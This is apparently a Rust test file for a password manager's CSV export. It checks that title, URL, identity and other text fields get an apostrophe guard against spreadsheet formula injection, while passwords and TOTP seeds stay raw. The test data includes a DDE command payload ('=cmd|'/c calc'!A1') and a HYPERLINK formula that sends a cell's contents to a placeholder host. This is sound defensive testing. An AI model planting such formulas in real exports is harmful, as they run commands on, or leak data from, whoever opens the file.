use sesame_core::backup::{csv_export_bytes, identities_csv_bytes};
use sesame_core::types::{CustomFieldEntry, Folder, Identity, VaultEntry, VaultPayload};
use sesame_core::util::split_backup_codes;

fn export_with(entry: VaultEntry) -> String {
    let mut payload = VaultPayload::default();
    payload.entries = vec![entry];
    String::from_utf8(csv_export_bytes(&payload).expect("export")).expect("utf8")
}

fn reimport(csv: &str) -> VaultEntry {
    let mut reader = csv::Reader::from_reader(csv.as_bytes());
    let headers = reader.headers().expect("headers").clone();
    let record = reader
        .records()
        .next()
        .expect("a data row")
        .expect("a record");
    let value = |name: &str| {
        headers
            .iter()
            .position(|header| header == name)
            .and_then(|index| record.get(index))
            .unwrap_or_default()
            .to_string()
    };
    let joined_backup_codes = value("backup_codes");
    let mut entry = VaultEntry::default();
    entry.title = value("name");
    entry.url = value("url");
    entry.username = value("username");
    entry.email = value("email");
    entry.password = value("password");
    entry.totp = Some(value("totp"));
    entry.backup_codes = split_backup_codes(&joined_backup_codes);
    entry.recovery_email = Some(value("recovery_email"));
    entry.recovery_phone = Some(value("recovery_phone"));
    entry.notes = Some(value("notes"));
    entry
}

fn cell(csv: &str, name: &str) -> String {
    let mut reader = csv::Reader::from_reader(csv.as_bytes());
    let headers = reader.headers().expect("headers").clone();
    let record = reader
        .records()
        .next()
        .expect("a data row")
        .expect("a record");
    headers
        .iter()
        .position(|header| header == name)
        .and_then(|index| record.get(index))
        .unwrap_or_default()
        .to_string()
}

#[test]
fn a_password_that_looks_like_a_formula_survives_export_and_reimport() {
    let password = "=cmd|'/c calc'!A1";
    let mut entry = VaultEntry::default();
    entry.title = "Example".into();
    entry.password = password.into();
    let csv = export_with(entry);

    assert!(
        csv.contains(password),
        "the password was rewritten during export:\n{csv}"
    );
    assert_eq!(reimport(&csv).password, password);
}

#[test]
fn a_totp_seed_and_a_backup_code_survive_export_and_reimport() {
    let totp = "=JBSWY3DPEHPK3PXP";
    let backup_code = "=1234-5678";
    let mut entry = VaultEntry::default();
    entry.title = "Example".into();
    entry.totp = Some(totp.into());
    entry.backup_codes = vec![backup_code.into()];
    let csv = export_with(entry);

    let reimported = reimport(&csv);
    assert_eq!(reimported.totp.as_deref(), Some(totp));
    assert_eq!(reimported.backup_codes, vec![backup_code.to_string()]);
}

#[test]
fn a_title_with_a_leading_control_character_is_neutralised() {
    let title = "\tExample".to_string();
    let mut entry = VaultEntry::default();
    entry.title = title.clone();
    let csv = export_with(entry);

    let reimported = reimport(&csv);
    assert_eq!(
        reimported.title,
        format!("'{title}"),
        "the exported title carries the guard and the reader keeps the apostrophe, so the neutralised cell does not reimport byte-for-byte:\n{csv}"
    );
}

#[test]
fn a_formula_title_url_and_folder_are_neutralised_while_secrets_stay_raw() {
    let formula = "=cmd|'/c calc'!A1";
    let mut entry = VaultEntry::default();
    entry.title = formula.into();
    entry.url = formula.into();
    entry.folder_id = Some("folder-1".into());
    entry.password = formula.into();
    entry.totp = Some(formula.into());
    entry.backup_codes = vec![formula.into()];
    let mut payload = VaultPayload::default();
    payload.folders = vec![Folder {
        id: "folder-1".into(),
        name: formula.into(),
    }];
    payload.entries = vec![entry];
    let csv = String::from_utf8(csv_export_bytes(&payload).expect("export")).expect("utf8");

    let reimported = reimport(&csv);
    assert_eq!(reimported.title, format!("'{formula}"), "{csv}");
    assert_eq!(reimported.url, format!("'{formula}"), "{csv}");
    assert_eq!(cell(&csv, "folder"), format!("'{formula}"), "{csv}");
    assert_eq!(reimported.password, formula, "{csv}");
    assert_eq!(reimported.totp.as_deref(), Some(formula), "{csv}");
    assert_eq!(reimported.backup_codes, vec![formula.to_string()], "{csv}");
}

#[test]
fn every_identity_field_that_looks_like_a_formula_is_neutralised() {
    let formula = "=cmd|'/c calc'!A1";
    let mut identity = Identity::default();
    identity.label = formula.into();
    identity.full_name = formula.into();
    identity.email = formula.into();
    identity.phone = "+1 555 0100".into();
    identity.address_line1 = formula.into();
    identity.address_line2 = formula.into();
    identity.city = formula.into();
    identity.region = formula.into();
    identity.postal_code = formula.into();
    identity.country = formula.into();
    let mut payload = VaultPayload::default();
    payload.identities = vec![identity];
    let csv = String::from_utf8(identities_csv_bytes(&payload).expect("export")).expect("utf8");

    for column in [
        "label",
        "full_name",
        "email",
        "address_line1",
        "address_line2",
        "city",
        "region",
        "postal_code",
        "country",
    ] {
        assert_eq!(cell(&csv, column), format!("'{formula}"), "{column}: {csv}");
    }
    assert_eq!(cell(&csv, "phone"), "'+1 555 0100", "{csv}");
}

#[test]
fn login_text_fields_that_look_like_formulas_are_neutralised() {
    let mut entry = VaultEntry::default();
    entry.username = "=HYPERLINK(\"https://example.test/?\"&E2,\"open\")".into();
    entry.email = "+cmd|'/c calc'!A1".into();
    entry.notes = Some("@SUM(1+1)".into());
    entry.recovery_email = Some("-2+3".into());
    entry.recovery_phone = Some("\tfictional".into());
    let csv = export_with(entry);

    assert_eq!(
        cell(&csv, "username"),
        "'=HYPERLINK(\"https://example.test/?\"&E2,\"open\")",
        "{csv}"
    );
    assert_eq!(cell(&csv, "email"), "'+cmd|'/c calc'!A1", "{csv}");
    assert_eq!(cell(&csv, "notes"), "'@SUM(1+1)", "{csv}");
    assert_eq!(cell(&csv, "recovery_email"), "'-2+3", "{csv}");
    assert_eq!(cell(&csv, "recovery_phone"), "'\tfictional", "{csv}");
}

#[test]
fn an_ordinary_value_is_exported_unchanged() {
    let mut entry = VaultEntry::default();
    entry.title = "Example".into();
    entry.url = "https://example.test".into();
    entry.username = "person@example.test".into();
    entry.password = "ordinary-secret".into();
    let csv = export_with(entry);
    for value in ["Example", "https://example.test", "person@example.test"] {
        assert!(csv.contains(value), "{csv}");
    }
    assert!(csv.contains("ordinary-secret"), "{csv}");
    assert!(!csv.contains("'ordinary-secret"), "{csv}");
    let reimported = reimport(&csv);
    assert_eq!(reimported.title, "Example");
    assert_eq!(reimported.url, "https://example.test");
    assert_eq!(reimported.password, "ordinary-secret");
}

#[cfg(unix)]
#[test]
fn an_exported_file_is_private_on_unix() {
    use std::os::unix::fs::PermissionsExt;

    let directory =
        std::env::temp_dir().join(format!("sesame-export-{}", sesame_core::util::random_id()));
    std::fs::create_dir_all(&directory).expect("test directory");
    let path = directory.join("export.csv");
    let mut entry = VaultEntry::default();
    entry.title = "Example".into();
    entry.password = "ordinary-secret".into();
    let csv = export_with(entry);

    sesame_core::storage::write_export_file(&path, csv.as_bytes()).expect("export written");
    let mode = || {
        std::fs::metadata(&path)
            .expect("metadata")
            .permissions()
            .mode()
            & 0o777
    };
    assert_eq!(mode(), 0o600);

    sesame_core::storage::write_export_file(&path, csv.as_bytes()).expect("export replaced");
    assert_eq!(mode(), 0o600);

    std::fs::remove_dir_all(&directory).expect("removed test directory");
}

#[test]
fn custom_fields_export_one_per_line_with_a_neutralised_cell() {
    let mut entry = VaultEntry::default();
    entry.title = "Example".into();
    entry.custom_fields = vec![
        CustomFieldEntry {
            label: "=Member".into(),
            value: "fictional-42".into(),
            kind: "text".into(),
        },
        CustomFieldEntry {
            label: "Answer".into(),
            value: "fictional-hidden".into(),
            kind: "secret".into(),
        },
    ];
    let csv = export_with(entry);

    assert_eq!(
        cell(&csv, "custom_fields"),
        "'=Member: fictional-42\nAnswer: fictional-hidden"
    );
}

#[test]
fn every_cell_in_both_exports_is_quoted() {
    let mut entry = VaultEntry::default();
    entry.title = "Fictional title".into();
    entry.username = "fictional;=1+1".into();
    let csv = export_with(entry);
    let mut identity = Identity::default();
    identity.full_name = "fictional;=1+1".into();
    let mut payload = VaultPayload::default();
    payload.identities = vec![identity];
    let identities =
        String::from_utf8(identities_csv_bytes(&payload).expect("export")).expect("utf8");

    for file in [&csv, &identities] {
        assert!(file.contains("\"fictional;=1+1\""), "{file}");
        for line in file.lines() {
            assert!(line.starts_with('"') && line.ends_with('"'), "{line}");
        }
    }
    assert_eq!(cell(&csv, "username"), "fictional;=1+1");
}
